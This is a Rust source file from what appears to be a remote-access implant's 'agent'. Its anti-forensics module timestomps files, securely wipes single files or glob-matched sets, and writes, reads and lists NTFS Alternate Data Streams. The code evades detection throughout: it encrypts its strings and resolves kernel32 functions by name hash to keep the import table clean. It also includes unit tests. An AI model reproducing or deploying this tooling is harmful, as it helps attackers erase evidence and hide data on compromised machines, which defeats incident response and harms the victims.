// src/agent/artifacts.rs
//
// File artifact management primitives for OPSEC:
// - Timestomping (copy/set file timestamps)
// - Secure deletion (multi-pass overwrite + delete)
// - NTFS Alternate Data Streams (write, read, list)

use std::fs;
use std::path::Path;
use rand::RngCore;
use crate::strcrypt_rt;
use strcrypt::aes_str;

// ── Timestomping ───────────────────────────────────────────────────────

/// Copy all timestamps (created, modified, accessed) from a reference
/// file to the target file.
pub fn timestomp_copy(target: &str, reference: &str) -> Result<String, String> {
    let ref_meta = fs::metadata(reference).map_err(|e| format!("{}: {}", aes_str!("Reference"), e))?;

    #[cfg(target_os = "windows")]
    {
        // On Windows we need SetFileTime to set all three timestamps
        let modified = ref_meta.modified().map_err(|e| format!("{}: {}", aes_str!("modified"), e))?;
        let accessed = ref_meta.accessed().map_err(|e| format!("{}: {}", aes_str!("accessed"), e))?;
        let created = ref_meta.created().map_err(|e| format!("{}: {}", aes_str!("created"), e))?;
        set_file_times_win(target, Some(created), Some(accessed), Some(modified))?;
        Ok(format!("{} {} → {}", aes_str!("Timestomped"), target, reference))
    }

    #[cfg(not(target_os = "windows"))]
    {
        // On Unix, use filetime crate equivalent via libc utimensat
        let modified = ref_meta.modified().map_err(|e| format!("{}: {}", aes_str!("modified"), e))?;
        let accessed = ref_meta.accessed().map_err(|e| format!("{}: {}", aes_str!("accessed"), e))?;
        set_file_times_unix(target, accessed, modified)?;
        Ok(format!("{} {} → {} {}", aes_str!("Timestomped"), target, reference, aes_str!("(mtime+atime)")))
    }
}

/// Set a file's timestamps to a specific Unix epoch value.
/// Format: timestomp:set <path> <unix_timestamp>
pub fn timestomp_epoch(path: &str, epoch_secs: i64) -> Result<String, String> {
    // A negative epoch wraps `as u64` to ~1.8e19 and the SystemTime add
    // overflows (panic with panic="abort" kills the agent), so reject it
    // before any conversion. checked_add guards the huge-positive case.
    if epoch_secs < 0 {
        return Err(format!("{}: {}", aes_str!("Invalid epoch"), epoch_secs));
    }
    let time = std::time::UNIX_EPOCH
        .checked_add(std::time::Duration::from_secs(epoch_secs as u64))
        .ok_or_else(|| format!("{}: {}", aes_str!("Epoch out of range"), epoch_secs))?;

    #[cfg(target_os = "windows")]
    {
        set_file_times_win(path, Some(time), Some(time), Some(time))?;
    }

    #[cfg(not(target_os = "windows"))]
    {
        set_file_times_unix(path, time, time)?;
    }

    let dt = chrono::DateTime::<chrono::Utc>::from(time);
    Ok(format!("{} {} {} {}", aes_str!("Timestamps set to"), dt.to_rfc3339(), aes_str!("on"), path))
}

#[cfg(target_os = "windows")]
fn set_file_times_win(
    path: &str,
    created: Option<std::time::SystemTime>,
    accessed: Option<std::time::SystemTime>,
    modified: Option<std::time::SystemTime>,
) -> Result<(), String> {
    use std::ffi::c_void;
    use std::os::windows::io::AsRawHandle;

    #[repr(C)]
    #[derive(Copy, Clone)]
    struct FILETIME { low: u32, high: u32 }

    /// Lazily resolved from kernel32.dll by name hash (import-table hygiene).
    unsafe fn SetFileTime(h: *mut c_void, created: *const FILETIME, accessed: *const FILETIME, modified: *const FILETIME) -> i32 {
        type F = unsafe extern "system" fn(*mut c_void, *const FILETIME, *const FILETIME, *const FILETIME) -> i32;
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(||
            crate::agent::injection::win_resolve::resolve_ptr(
                b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(b"SetFileTime")));
        // Never call through a null resolution (unfollowable forwarder);
        // returning FALSE maps to a clean error at the call site instead
        // of a jump to address 0 that kills the agent.
        if p == 0 { return 0; }
        let f: F = unsafe { std::mem::transmute(p) };
        unsafe { f(h, created, accessed, modified) }
    }

    fn systime_to_filetime(t: std::time::SystemTime) -> FILETIME {
        // Windows FILETIME: 100ns intervals since 1601-01-01
        // Unix epoch offset: 11644473600 seconds
        let dur = t.duration_since(std::time::UNIX_EPOCH).unwrap_or_default();
        let intervals = (dur.as_secs() + 11644473600) * 10_000_000 + dur.subsec_nanos() as u64 / 100;
        FILETIME { low: intervals as u32, high: (intervals >> 32) as u32 }
    }

    let file = fs::OpenOptions::new().write(true).open(path).map_err(|e| format!("{}: {}", aes_str!("Open"), e))?;
    let handle = file.as_raw_handle() as *mut c_void;

    let c = created.map(systime_to_filetime);
    let a = accessed.map(systime_to_filetime);
    let m = modified.map(systime_to_filetime);

    let c_ptr = c.as_ref().map(|f| f as *const FILETIME).unwrap_or(std::ptr::null());
    let a_ptr = a.as_ref().map(|f| f as *const FILETIME).unwrap_or(std::ptr::null());
    let m_ptr = m.as_ref().map(|f| f as *const FILETIME).unwrap_or(std::ptr::null());

    unsafe {
        if SetFileTime(handle, c_ptr, a_ptr, m_ptr) == 0 {
            return Err(aes_str!("SetFileTime failed"));
        }
    }
    Ok(())
}

#[cfg(not(target_os = "windows"))]
fn set_file_times_unix(path: &str, accessed: std::time::SystemTime, modified: std::time::SystemTime) -> Result<(), String> {
    use std::ffi::CString;

    #[repr(C)]
    struct Timespec { tv_sec: i64, tv_nsec: i64 }

    extern "C" {
        fn utimensat(dirfd: i32, path: *const i8, times: *const Timespec, flags: i32) -> i32;
    }

    fn systime_to_timespec(t: std::time::SystemTime) -> Timespec {
        let dur = t.duration_since(std::time::UNIX_EPOCH).unwrap_or_default();
        Timespec { tv_sec: dur.as_secs() as i64, tv_nsec: dur.subsec_nanos() as i64 }
    }

    let c_path = CString::new(path).map_err(|_| aes_str!("Invalid path"))?;
    let times = [systime_to_timespec(accessed), systime_to_timespec(modified)];

    unsafe {
        // AT_FDCWD = -100
        if utimensat(-100, c_path.as_ptr(), times.as_ptr(), 0) != 0 {
            return Err(format!("{}: {}", aes_str!("utimensat failed"), std::io::Error::last_os_error()));
        }
    }
    Ok(())
}

// ── Secure Deletion ────────────────────────────────────────────────────

/// Overwrite a file with random data (3 passes), then zero, then delete.
/// More thorough than simple `remove_file` but not DOD-grade (which
/// doesn't matter on SSDs anyway - this defeats casual forensics).
pub fn secure_delete(path: &str) -> Result<String, String> {
    let meta = fs::metadata(path).map_err(|e| format!("{}: {}", aes_str!("Stat"), e))?;
    let size = meta.len() as usize;

    if size == 0 {
        fs::remove_file(path).map_err(|e| format!("{}: {}", aes_str!("Delete"), e))?;
        return Ok(format!("{}: {}", aes_str!("Deleted empty file"), path));
    }

    let mut rng = rand::thread_rng();

    // 3 passes of random data
    for pass in 0..3 {
        let mut buf = vec![0u8; size.min(65536)];
        let mut file = fs::OpenOptions::new().write(true).open(path)
            .map_err(|e| format!("{} {}: {}", aes_str!("Open pass"), pass, e))?;

        let mut remaining = size;
        while remaining > 0 {
            let chunk = remaining.min(buf.len());
            rng.fill_bytes(&mut buf[..chunk]);
            use std::io::Write;
            file.write_all(&buf[..chunk]).map_err(|e| format!("{} {}: {}", aes_str!("Write pass"), pass, e))?;
            remaining -= chunk;
        }
        file.sync_all().map_err(|e| format!("{} {}: {}", aes_str!("Sync pass"), pass, e))?;
    }

    // Final zero pass
    {
        let mut file = fs::OpenOptions::new().write(true).open(path)
            .map_err(|e| format!("{}: {}", aes_str!("Open zero pass"), e))?;
        let zeros = vec![0u8; size.min(65536)];
        let mut remaining = size;
        while remaining > 0 {
            let chunk = remaining.min(zeros.len());
            use std::io::Write;
            file.write_all(&zeros[..chunk]).map_err(|e| format!("{}: {}", aes_str!("Write zero"), e))?;
            remaining -= chunk;
        }
        file.sync_all().map_err(|e| format!("{}: {}", aes_str!("Sync zero"), e))?;
    }

    // Truncate to 0
    fs::OpenOptions::new().write(true).truncate(true).open(path)
        .map_err(|e| format!("{}: {}", aes_str!("Truncate"), e))?;

    // Delete
    fs::remove_file(path).map_err(|e| format!("{}: {}", aes_str!("Delete"), e))?;

    Ok(format!("{}: {} ({} {}, {})", aes_str!("Securely deleted"), path, size, aes_str!("bytes"), aes_str!("4 passes")))
}

/// Secure-delete all files matching a glob pattern in a directory.
pub fn secure_delete_glob(dir: &str, pattern: &str) -> Result<String, String> {
    let dir_path = Path::new(dir);
    if !dir_path.is_dir() { return Err(format!("{}: {}", aes_str!("Not a directory"), dir)); }

    let mut count = 0;
    let mut errors = 0;

    if let Ok(entries) = fs::read_dir(dir_path) {
        for entry in entries.flatten() {
            let name = entry.file_name().to_string_lossy().to_string();
            if matches_simple_glob(&name, pattern) && entry.path().is_file() {
                match secure_delete(&entry.path().to_string_lossy()) {
                    Ok(_) => count += 1,
                    Err(_) => errors += 1,
                }
            }
        }
    }

    Ok(format!("{} {} {} ({} {}) {} '{}' {} {}", aes_str!("Deleted"), count, aes_str!("files"), errors, aes_str!("errors"), aes_str!("matching"), pattern, aes_str!("in"), dir))
}

/// Simple glob matching (supports * and ? only).
fn matches_simple_glob(name: &str, pattern: &str) -> bool {
    let mut n = name.chars().peekable();
    let mut p = pattern.chars().peekable();

    while let Some(&pc) = p.peek() {
        match pc {
            '*' => {
                p.next();
                if p.peek().is_none() { return true; }
                while n.peek().is_some() {
                    let remaining_name: String = n.clone().collect();
                    let remaining_pattern: String = p.clone().collect();
                    if matches_simple_glob(&remaining_name, &remaining_pattern) { return true; }
                    n.next();
                }
                return false;
            }
            '?' => { p.next(); if n.next().is_none() { return false; } }
            c => { p.next(); if n.next() != Some(c) { return false; } }
        }
    }
    n.peek().is_none()
}

// ── NTFS Alternate Data Streams (Windows) ──────────────────────────────

/// ERROR_HANDLE_EOF: FindNextStreamW reports this through GetLastError
/// when the enumeration is simply exhausted - the NORMAL end of the loop,
/// not a failure.
#[cfg(any(target_os = "windows", test))]
const ERROR_HANDLE_EOF: u32 = 38;

/// Format one enumerated stream for display, skipping the default
/// anonymous stream. Pure so the filter/format rules are unit-testable
/// on every target (and cannot panic).
#[cfg(any(target_os = "windows", test))]
fn ads_display_line(name: &str, size: i64) -> Option<String> {
    if name == aes_str!("::$DATA") {
        None
    } else {
        Some(format!("{} ({} {})", name, size, aes_str!("bytes")))
    }
}

/// FindFirstStreamW failure sentinel check. The API fails with
/// INVALID_HANDLE_VALUE (-1), not NULL - validating only one of the two is
/// the classic bug that lets a bogus handle reach FindNextStreamW /
/// FindClose. Pure so the rule is unit-testable off Windows.
#[cfg(any(target_os = "windows", test))]
fn is_invalid_find_handle(raw: usize) -> bool {
    raw == 0 || raw == usize::MAX
}

/// One enumerated stream, already decoded out of the raw Win32 record.
#[cfg(any(target_os = "windows", test))]
struct StreamRec {
    name: String,
    size: i64,
}

/// Core ADS enumeration loop, abstracted over the raw Win32 calls so the
/// control flow (EOF vs error, exactly-once close, no panicking ops) is
/// unit-testable without Windows.
///
/// Contract:
/// * `handle` comes from a SUCCESSFUL "first" call and `first_rec` is
/// the record that call produced.
/// * `next` returns the next record, or None when FindNextStreamW
/// returns FALSE; `last_error` then disambiguates normal end
/// (ERROR_HANDLE_EOF) from a real failure.
/// * `close` runs exactly once, on every exit path, always with the
/// original handle (never null, never INVALID_HANDLE_VALUE).
#[cfg(any(target_os = "windows", test))]
fn collect_streams<Next, Close, LastErr>(
    handle: isize,
    first_rec: StreamRec,
    mut next: Next,
    close: Close,
    mut last_error: LastErr,
) -> Result<Vec<String>, String>
where
    Next: FnMut(isize) -> Option<StreamRec>,
    Close: FnOnce(isize),
    LastErr: FnMut() -> u32,
{
    let mut out = Vec::new();
    let mut rec = first_rec;
    loop {
        if let Some(line) = ads_display_line(&rec.name, rec.size) {
            out.push(line);
        }
        match next(handle) {
            Some(r) => rec = r,
            None => {
                let err = last_error();
                close(handle);
                return if err == ERROR_HANDLE_EOF {
                    Ok(out)
                } else {
                    Err(format!("{}: {} {}", aes_str!("ADS enumeration failed"), aes_str!("error"), err))
                };
            }
        }
    }
}

/// Write data to an NTFS Alternate Data Stream.
/// ADS path format: "C:\path\file.txt:stream_name"
pub fn ads_write(file_path: &str, stream_name: &str, data: &[u8]) -> Result<String, String> {
    #[cfg(target_os = "windows")]
    {
        let ads_path = format!("{}:{}", file_path, stream_name);
        fs::write(&ads_path, data).map_err(|e| format!("{}: {}", aes_str!("ADS write"), e))?;
        Ok(format!("{} {} {} {}:{}", aes_str!("Wrote"), data.len(), aes_str!("bytes to"), file_path, stream_name))
    }

    #[cfg(not(target_os = "windows"))]
    {
        let _ = (file_path, stream_name, data);
        Err(aes_str!("ADS is NTFS/Windows-only"))
    }
}

/// Read data from an NTFS Alternate Data Stream.
pub fn ads_read(file_path: &str, stream_name: &str) -> Result<Vec<u8>, String> {
    #[cfg(target_os = "windows")]
    {
        let ads_path = format!("{}:{}", file_path, stream_name);
        fs::read(&ads_path).map_err(|e| format!("{}: {}", aes_str!("ADS read"), e))
    }

    #[cfg(not(target_os = "windows"))]
    {
        let _ = (file_path, stream_name);
        Err(aes_str!("ADS is NTFS/Windows-only"))
    }
}

/// List all ADS on a file by parsing FindFirstStreamW / FindNextStreamW.
///
/// Robustness contract (this command used to kill the agent process):
/// * an unresolvable API pointer is a clean error, NEVER a call through
/// address 0;
/// * FindFirstStreamW failure (INVALID_HANDLE_VALUE or NULL) is a clean
/// error carrying the GetLastError code, not a crash and not a bogus
/// "no streams" success;
/// * the enumeration loop stops on FindNextStreamW == FALSE and treats
/// ERROR_HANDLE_EOF as the normal end (anything else is an error);
/// * FindClose runs exactly once and only on a real handle;
/// * no unwrap/expect/index panics anywhere in the FFI-adjacent path
/// (release agents build with panic="abort" - any panic IS the crash).
pub fn ads_list(file_path: &str) -> Result<Vec<String>, String> {
    #[cfg(target_os = "windows")]
    {
        use std::ffi::c_void;

        #[repr(C)]
        struct WIN32_FIND_STREAM_DATA {
            stream_size: i64,
            stream_name: [u16; 296],
        }

        impl WIN32_FIND_STREAM_DATA {
            fn new() -> Self {
                WIN32_FIND_STREAM_DATA { stream_size: 0, stream_name: [0u16; 296] }
            }

            /// Decode the record without any panicking op: the name is
            /// NUL-terminated in practice; if it ever were not, fall back
            /// to the full buffer instead of indexing past it.
            fn to_rec(&self) -> StreamRec {
                let len = self.stream_name.iter()
                    .position(|&c| c == 0)
                    .unwrap_or(self.stream_name.len());
                StreamRec {
                    name: String::from_utf16_lossy(&self.stream_name[..len]),
                    size: self.stream_size,
                }
            }
        }

        /// Resolve a kernel32 export by name hash. `None` means the
        /// resolver could not find it (e.g. an unfollowable forwarder);
        /// transmuting and calling 0 here is what used to kill the agent.
        fn resolve(name: &'static [u8]) -> Option<usize> {
            let p = crate::agent::injection::win_resolve::resolve_ptr(
                b"kernel32.dll\0", crate::agent::injection::win_resolve::fnv1a_32(name));
            if p == 0 { None } else { Some(p) }
        }

        type FFirst = unsafe extern "system" fn(*const u16, u32, *mut WIN32_FIND_STREAM_DATA, u32) -> *mut c_void;
        type FNext  = unsafe extern "system" fn(*mut c_void, *mut WIN32_FIND_STREAM_DATA) -> i32;
        type FClose = unsafe extern "system" fn(*mut c_void) -> i32;
        type FGle   = unsafe extern "system" fn() -> u32;

        let (p_first, p_next, p_close, p_gle) = match (
            resolve(b"FindFirstStreamW"),
            resolve(b"FindNextStreamW"),
            resolve(b"FindClose"),
            resolve(b"GetLastError"),
        ) {
            (Some(a), Some(b), Some(c), Some(d)) => (a, b, c, d),
            _ => return Err(aes_str!("ADS enumeration API unavailable")),
        };

        let wide_path: Vec<u16> = file_path.encode_utf16().chain(std::iter::once(0)).collect();
        let mut data = WIN32_FIND_STREAM_DATA::new();

        unsafe {
            let f_first: FFirst = std::mem::transmute(p_first);
            let f_next: FNext = std::mem::transmute(p_next);
            let f_close: FClose = std::mem::transmute(p_close);
            let f_gle: FGle = std::mem::transmute(p_gle);

            let raw = f_first(wide_path.as_ptr(), 0, &mut data, 0);
            // Reject BOTH failure sentinels so only a real handle reaches
            // FindNextStreamW / FindClose.
            if is_invalid_find_handle(raw as usize) {
                let err = f_gle();
                return Err(format!("{} '{}': {} {}", aes_str!("Cannot enumerate streams on"), file_path, aes_str!("error"), err));
            }
            let handle = raw as isize;

            collect_streams(
                handle,
                data.to_rec(),
                |h| {
                    let mut d = WIN32_FIND_STREAM_DATA::new();
                    if f_next(h as *mut c_void, &mut d) == 0 { None } else { Some(d.to_rec()) }
                },
                |h| { let _ = f_close(h as *mut c_void); },
                || f_gle(),
            )
        }
    }

    #[cfg(not(target_os = "windows"))]
    {
        let _ = file_path;
        Err(aes_str!("ADS is NTFS/Windows-only"))
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::io::Write;

    #[test]
    fn test_glob_exact_match() {
        assert!(matches_simple_glob("file.txt", "file.txt"));
        assert!(!matches_simple_glob("file.txt", "file.log"));
    }

    #[test]
    fn test_glob_star_suffix() {
        assert!(matches_simple_glob("file.txt", "*.txt"));
        assert!(matches_simple_glob("report.txt", "*.txt"));
        assert!(!matches_simple_glob("file.log", "*.txt"));
    }

    #[test]
    fn test_glob_star_prefix() {
        assert!(matches_simple_glob("file.txt", "file.*"));
        assert!(matches_simple_glob("file.log", "file.*"));
        assert!(!matches_simple_glob("data.log", "file.*"));
    }

    #[test]
    fn test_glob_star_middle() {
        assert!(matches_simple_glob("file_backup.txt", "file*txt"));
        assert!(matches_simple_glob("filetxt", "file*txt"));
    }

    #[test]
    fn test_glob_question_mark() {
        assert!(matches_simple_glob("file1.txt", "file?.txt"));
        assert!(matches_simple_glob("fileA.txt", "file?.txt"));
        assert!(!matches_simple_glob("file12.txt", "file?.txt"));
    }

    #[test]
    fn test_glob_star_only() {
        assert!(matches_simple_glob("anything", "*"));
        assert!(matches_simple_glob("", "*"));
    }

    #[test]
    fn test_glob_empty_pattern() {
        assert!(matches_simple_glob("", ""));
        assert!(!matches_simple_glob("notempty", ""));
    }

    #[test]
    fn test_secure_delete_creates_and_removes() {
        let dir = std::env::temp_dir().join("rcm_test_secure_delete");
        let _ = fs::create_dir_all(&dir);
        let path = dir.join("secret.txt");
        fs::write(&path, "top secret data that should be wiped").unwrap();
        assert!(path.exists());

        let result = secure_delete(&path.to_string_lossy());
        assert!(result.is_ok());
        assert!(!path.exists());

        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn test_secure_delete_empty_file() {
        let path = std::env::temp_dir().join("rcm_test_empty_delete.tmp");
        fs::write(&path, "").unwrap();
        let result = secure_delete(&path.to_string_lossy());
        assert!(result.is_ok());
        assert!(!path.exists());
    }

    #[test]
    fn test_secure_delete_nonexistent() {
        let result = secure_delete("/tmp/rcm_does_not_exist_12345.tmp");
        assert!(result.is_err());
    }

    #[test]
    fn test_secure_delete_glob_pattern() {
        let dir = std::env::temp_dir().join("rcm_test_glob_delete");
        let _ = fs::create_dir_all(&dir);
        fs::write(dir.join("log1.tmp"), "data1").unwrap();
        fs::write(dir.join("log2.tmp"), "data2").unwrap();
        fs::write(dir.join("keep.txt"), "keep").unwrap();

        let result = secure_delete_glob(&dir.to_string_lossy(), "*.tmp");
        assert!(result.is_ok());
        assert!(!dir.join("log1.tmp").exists());
        assert!(!dir.join("log2.tmp").exists());
        assert!(dir.join("keep.txt").exists());

        let _ = fs::remove_dir_all(&dir);
    }

    // ── ADS enumeration control flow (mocked handles, no Windows API) ────

    #[test]
    fn test_find_handle_sentinels() {
        // INVALID_HANDLE_VALUE (-1) is the documented failure return and
        // MUST be rejected; NULL is rejected too (defence in depth); any
        // real handle passes.
        assert!(is_invalid_find_handle(usize::MAX));
        assert!(is_invalid_find_handle(0));
        assert!(!is_invalid_find_handle(0x149e_dc52_210));
    }

    #[test]
    fn test_ads_display_line_skips_default_stream() {
        assert!(ads_display_line("::$DATA", 1234).is_none());
    }

    #[test]
    fn test_ads_display_line_formats_named_stream() {
        let line = ads_display_line(":secret:$DATA", 42).expect("named stream must be shown");
        assert!(line.contains(":secret:$DATA"));
        assert!(line.contains("42"));
    }

    /// Normal end: records flow until `next` reports None with
    /// ERROR_HANDLE_EOF; the handle is closed exactly once and named
    /// streams (not the default one) are returned.
    #[test]
    fn test_collect_streams_eof_end_closes_once() {
        let recs = vec![
            StreamRec { name: ":a:$DATA".into(), size: 1 },
            StreamRec { name: "::$DATA".into(), size: 99 },
        ];
        let closed = std::cell::Cell::new(0);
        let closed_with = std::cell::Cell::new(0isize);
        let idx = std::cell::Cell::new(0usize);
        let result = collect_streams(
            0x1234,
            StreamRec { name: "::$DATA".into(), size: 7 },
            |_h| {
                let i = idx.get();
                idx.set(i + 1);
                if i < recs.len() {
                    Some(StreamRec { name: recs[i].name.clone(), size: recs[i].size })
                } else {
                    None
                }
            },
            |h| { closed.set(closed.get() + 1); closed_with.set(h); },
            || ERROR_HANDLE_EOF,
        );
        let out = result.expect("EOF must be Ok, not an error");
        assert_eq!(out.len(), 1, "default stream filtered, named stream kept");
        assert!(out[0].contains(":a:$DATA"));
        assert_eq!(closed.get(), 1, "close must run exactly once");
        assert_eq!(closed_with.get(), 0x1234, "close must get the original handle");
    }

    /// A FindNextStreamW failure that is NOT EOF surfaces as an error,
    /// and the handle is still closed exactly once.
    #[test]
    fn test_collect_streams_real_error_still_closes() {
        let closed = std::cell::Cell::new(0);
        let result = collect_streams(
            5,
            StreamRec { name: ":a:$DATA".into(), size: 1 },
            |_h| None,
            |_h| closed.set(closed.get() + 1),
            || 5, // ERROR_ACCESS_DENIED, not EOF
        );
        assert!(result.is_err(), "non-EOF failure must be an error");
        assert_eq!(closed.get(), 1);
    }

    /// File whose only stream is the default one: Ok(empty), close once.
    #[test]
    fn test_collect_streams_no_named_streams() {
        let closed = std::cell::Cell::new(0);
        let result = collect_streams(
            9,
            StreamRec { name: "::$DATA".into(), size: 0 },
            |_h| None,
            |_h| closed.set(closed.get() + 1),
            || ERROR_HANDLE_EOF,
        );
        assert_eq!(result.expect("EOF ok").len(), 0);
        assert_eq!(closed.get(), 1);
    }

    /// Non-Windows agents must give the standard loud error for ADS.
    #[cfg(not(target_os = "windows"))]
    #[test]
    fn test_ads_list_non_windows_loud_error() {
        let err = ads_list("/tmp/whatever").expect_err("ADS is windows-only");
        assert!(err.contains("Windows-only"), "unexpected error: {}", err);
    }

    #[test]
    fn test_timestomp_epoch() {
        let path = std::env::temp_dir().join("rcm_test_timestomp.tmp");
        fs::write(&path, "test").unwrap();

        // Set to UTC
        let result = timestomp_epoch(&path.to_string_lossy(), 1577836800);
        assert!(result.is_ok());

        let meta = fs::metadata(&path).unwrap();
        let modified = meta.modified().unwrap();
        let epoch = modified.duration_since(std::time::UNIX_EPOCH).unwrap().as_secs();
        assert_eq!(epoch, 1577836800);

        let _ = fs::remove_file(&path);
    }
}
